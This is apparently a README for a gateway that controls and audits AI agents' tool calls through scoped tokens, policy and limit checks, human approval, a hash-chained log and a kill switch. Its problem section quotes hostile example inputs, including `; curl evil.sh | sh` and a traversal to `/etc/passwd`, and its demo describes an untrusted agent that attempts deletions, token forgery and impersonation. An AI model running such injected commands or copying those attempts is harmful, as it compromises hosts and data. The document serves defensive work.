# Zero-Trust MCP & Tool Gateway with Live Blast-Radius Console

A stateless gateway between AI agents and every tool they can touch: MCP servers, REST APIs and gRPC services. Agents never talk to a tool directly. Each call must carry a short-lived scoped token, and it is checked against the tool's schema, PostgreSQL policy rules and Redis rate, loop and spend limits. Risky writes are held until a human approves them, and every hop is recorded in an append-only, hash-chained audit log. A live node-and-wire console streams each hop with its latency and token spend, shows each agent's blast radius, and has a global kill switch.

## The problem

A typical local MCP setup runs tools over STDIO with the agent's own privileges:
- **No central authentication:** any process that can spawn the server can call any of its tools.
- **No audit:** nobody can say later which agent ran which command with which arguments.
- **No parameter validation:** a prompt-injected agent passes `../../etc/passwd`, `; curl evil.sh | sh` or `amount: 5000` straight through to your host, database or payment API.
- **Over-privilege:** an agent that needs one read tool gets every tool the server exposes, including the ones that delete things.

## Architecture

```
            ┌──────────────────────────── gateway (stateless, N instances) ────────────────────────────┐
 agents ───▶│ token → scope → schema → policy → limits → approval → audit ──▶ MCP / REST / gRPC        │──▶ tool servers
 (Bearer    │   │       │        │        │         │         │          │      backends              │
  JWT)      └───┼───────┼────────┼────────┼─────────┼─────────┼──────────┼────────────────────────────┘
                ▼       ▼        ▼        ▼         ▼         ▼          ▼
           PostgreSQL: agents · scoped_capabilities · access_tokens · policy_rules · upstreams ·
                       upstream_tools · approval_requests · tool_audit_log (append-only, hash-chained)
           Redis:      sliding-window rate limits · loop guard · hourly spend caps · failed-login throttle
                          │ LISTEN/NOTIFY (audit, approvals, config)
                          ▼
              live blast-radius console (SSE)
```

### Protocol proxy

- **Inbound:** the MCP Streamable HTTP transport (`POST /mcp`, protocol versions 2025-03-26 to 2025-11-25). Tested with the official TypeScript SDK client.
- **Outbound federation.** Each upstream is one of three kinds:
  - **`mcp`:** a Streamable HTTP MCP server. It can answer in JSON or SSE, and sessions are handled.
  - **`rest`:** the gateway imports an **OpenAPI 3** document, resolving local `$ref`s. Each operation becomes a tool: path and query parameters map to arguments, and a JSON body becomes `body`. You can also list routes explicitly.
  - **`grpc`:** the gateway parses the `.proto` source and turns each unary method into a tool. The JSON Schema is derived from the request message (enums, repeated fields, maps, nested messages and 64-bit integers), and calls go through `@grpc/grpc-js`.
- **One namespace.** Every tool appears to agents as `<upstream>__<tool>`, with a risk level of `read`, `write` or `delete`:
  - MCP tools take risk from their annotations. An unannotated tool counts as destructive, as the MCP spec says.
  - REST tools take it from the HTTP method, or an `x-risk` field.
  - gRPC tools take it from the method name, or an override in the upstream's config.
- **Stateless:**
  - Identity, policy and approvals live in PostgreSQL, and limits live in Redis, so any instance can serve any request.
  - A decision made on one instance releases a call waiting on another, through `LISTEN/NOTIFY`.
  - The kill switch cuts in-flight calls on every instance.

### DBMS layer

| Table | Holds |
|---|---|
| `agents` | Identity, scrypt secret hash, maximum token lifetime, hourly token-spend cap, enabled flag |
| `scoped_capabilities` | One row per capability glob (`tool:crm/get*`): the most any token for the agent can carry |
| `access_tokens` | Every issued JWT by `jti`, with its scopes, expiry and revocation time |
| `policy_rules` | `allow`/`deny` over `upstream/tool` globs, for all agents or one. Optional `param_schema` (JSON Schema), `rate_limit_per_min`, and `approval` (`risk` / `always` / `never`) |
| `upstreams`, `upstream_tools` | Federated servers and their discovered catalog: input schema, risk and call binding |
| `approval_requests` | Calls held for a human: redacted arguments, status, who decided and when |
| `tool_audit_log` | Append-only and hash-chained. Each row has the event, decision, the stage that decided, risk, latency, tokens in and out, and approval id |

The audit log can't be quietly edited:
- Triggers block `UPDATE`, `DELETE` and `TRUNCATE`.
- Each row's SHA-256 hash covers the previous row's hash.
- `tool_audit_verify()` names the first row that was altered.
- Allowed calls are written to the log *before* they are forwarded, so if the write fails, the call never runs.

Redis holds everything that has to be fast and shared. Each check is one atomic Lua script that uses Redis's own clock, so instances with drifting clocks still agree:
- **Per-rule rate limits:** a sliding-window log, per agent and tool.
- **Loop guard:** the same agent making the same call (tool plus arguments) more than `LOOP_LIMIT` times per window is stopped.
- **Spend caps:** estimated tokens of arguments and results, per agent, over a rolling hour.
- **Failed-login throttle** on the token endpoint.

### Human-in-the-loop gate

When the matching allow rule says `approval: risk` (the default) and the tool is `write` or `delete`, or the rule says `always`, the call is held:

1. An `approval_requests` row is written, and `approval.requested` is audited.
2. The agent's HTTP request stays open. MCP clients that accept SSE get `notifications/progress` every 10 seconds explaining the wait.
3. A human clicks **Approve call** or **Reject call** in the console. That hits `POST /api/admin/approvals/:id`, and any instance can take it.
4. On approval, the gateway checks again: the token must still be valid and the kill switch off. Only then is the call forwarded.
5. If nobody decides within `APPROVAL_TIMEOUT_MS` (120 seconds by default), the call expires and is refused. If the client hangs up, the request is cancelled. The kill switch cancels everything waiting.

MCP SDK clients reset their request timeout only when told to. Pass `onprogress`, and either `resetTimeoutOnProgress: true` or a `timeout` longer than the approval window.

### Live blast-radius console

`/dashboard/` shows agents, the gateway's seven checks (Token, Scope, Schema, Policy, Limits, Approval, Audit) and every federated tool server, joined by wires:
- **Every hop:** a pulse runs out to the tool and back. The wire is labelled with that hop's latency and token spend, and the check that refused a call lights up red.
- **Blast radius:** select an agent to dim everything it cannot reach. The panel counts the read, write and delete tools it can reach, and flags any write it can make without human approval.
- **Approvals:** waiting calls queue at the top of the panel with their redacted arguments, a countdown, and **Approve call** / **Reject call**.
- **Kill switch:**
  - Revokes every token.
  - Refuses every waiting call.
  - Aborts in-flight upstream calls on every instance.
  - Refuses all traffic until it is released.
- **Control:** turn rules, agents and tool servers on and off; revoke tokens; rotate secrets; register agents, rules and tool servers; verify the audit chain.

The console is keyboard-accessible, respects reduced motion, and works down to 390px wide.

## Quick start

You need Node 22+ and a Redis-compatible server:
- macOS or Linux: `docker run -p 6379:6379 redis:7`
- Windows: Memurai, or Redis in WSL or Docker

```bash
npm install
npm run demo
```

The demo starts:
- an embedded PostgreSQL
- the tool servers: three MCP servers (docs, ops, billing), a REST CRM described by OpenAPI, and a gRPC infrastructure service
- the gateway
- four simulated agents

One of the agents is an "untrusted plugin" with a `tool:*/*` ceiling. It tries to decommission hosts, delete customers, read `/etc/passwd`, forge tokens and impersonate other agents. Open the printed console URL and paste the admin token. Then approve or reject the ops agent's reboots and the support bot's refunds as they arrive.

With Docker Compose (PostgreSQL, Redis and the gateway):

```bash
export TOKEN_SIGNING_KEY=$(openssl rand -base64 32) ADMIN_TOKEN=$(openssl rand -base64 24)
docker compose up --build
```

## Connecting an agent

```bash
# 1. A short-lived token (client_secret_basic or client_secret_post), narrowed to what this task needs
curl -s -u support-bot:$SECRET localhost:8080/oauth/token -d grant_type=client_credentials -d 'scope=tool:crm/*'

# 2. Use it as a normal Streamable HTTP MCP server
curl -s localhost:8080/mcp -H "authorization: Bearer $TOKEN" -H 'content-type: application/json' \
  -d '{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"crm__getCustomer","arguments":{"id":"C-101"}}}'
```

`tools/list` returns only the tools that token can reach. Each one carries `_meta["mcp-gateway/risk"]` and `_meta["mcp-gateway/approval"]`. A refusal comes back as an `isError` tool result that gives the reason, so the model can adjust instead of retrying blindly.

## Registering tool servers

```bash
H='authorization: Bearer '$ADMIN_TOKEN
# MCP
curl -H "$H" localhost:8080/api/admin/upstreams -d '{"id":"github","kind":"mcp","endpoint":"https://mcp.example.com/mcp","auth_env":"GITHUB_MCP_AUTH"}'
# REST via OpenAPI (URL relative to the endpoint, or an inline document)
curl -H "$H" localhost:8080/api/admin/upstreams -d '{"id":"crm","kind":"rest","endpoint":"https://crm.internal","config":{"openapi":"/openapi.json"}}'
# gRPC from proto source
curl -H "$H" localhost:8080/api/admin/upstreams -d '{"id":"infra","kind":"grpc","endpoint":"infra.internal:50051","config":{"proto":"syntax = \"proto3\"; ...","service":"acme.Infra","tls":true}}'
```

## Admin API

All routes need `Authorization: Bearer $ADMIN_TOKEN`.

| Method | Path | |
|---|---|---|
| GET | `/api/admin/state` | Agents with capabilities and hourly spend, tool servers and tools, rules, live tokens, pending approvals, 15-minute stats |
| GET | `/api/admin/events` | Server-sent events: `audit`, `approval`, `config` |
| GET | `/api/admin/audit?limit=&before=` · `/audit/verify` | Read the audit log and verify its hash chain |
| POST · PATCH | `/api/admin/agents[/:id]` | `capabilities`, `enabled`, `spend_cap_per_hour`, `max_token_ttl`. A change to capabilities revokes live tokens. |
| GET | `/api/admin/agents/:id/blast-radius` | Every tool the agent could reach, its risk, and whether approval stands in the way |
| POST | `/api/admin/agents/:id/rotate-secret` · `/revoke-tokens` · `/api/admin/tokens/:jti/revoke` | |
| POST · PATCH · DELETE | `/api/admin/policies[/:id]` | |
| POST · PATCH | `/api/admin/upstreams[/:id]` · POST `/:id/refresh` | |
| GET · POST | `/api/admin/approvals` · `/api/admin/approvals/:id` `{ "decision": "approve" \| "reject", "note"? }` | |
| POST | `/api/admin/kill-switch` `{ "engaged": true }` | |

## Hardening notes

- Run the gateway as a database role with only `INSERT` and `SELECT` on `tool_audit_log`. Copy the latest `hash` somewhere outside the database from time to time, to anchor the chain.
- Upstream credentials stay in environment variables (`auth_env`); the database stores only the variable's name.
- REST path parameters are encoded, and `.` or `..` values are refused, so an argument cannot rewrite the request path. Redirects are refused, and upstream responses are capped at 8 MB.
- `Origin` headers are checked against the configured public URL, an allow-list and loopback addresses, never against `Host`, so DNS rebinding can't get through. Request bodies are size-limited, and the console sends a strict CSP.

## Development

```bash
npm run typecheck
REDIS_URL=redis://127.0.0.1:6379 npm test   # embedded PostgreSQL + a real Redis; 60 tests
npm run dev                                 # gateway with reload (needs DATABASE_URL, REDIS_URL, TOKEN_SIGNING_KEY, ADMIN_TOKEN)
```

Configuration options are listed in [`.env.example`](.env.example).

## License

MIT
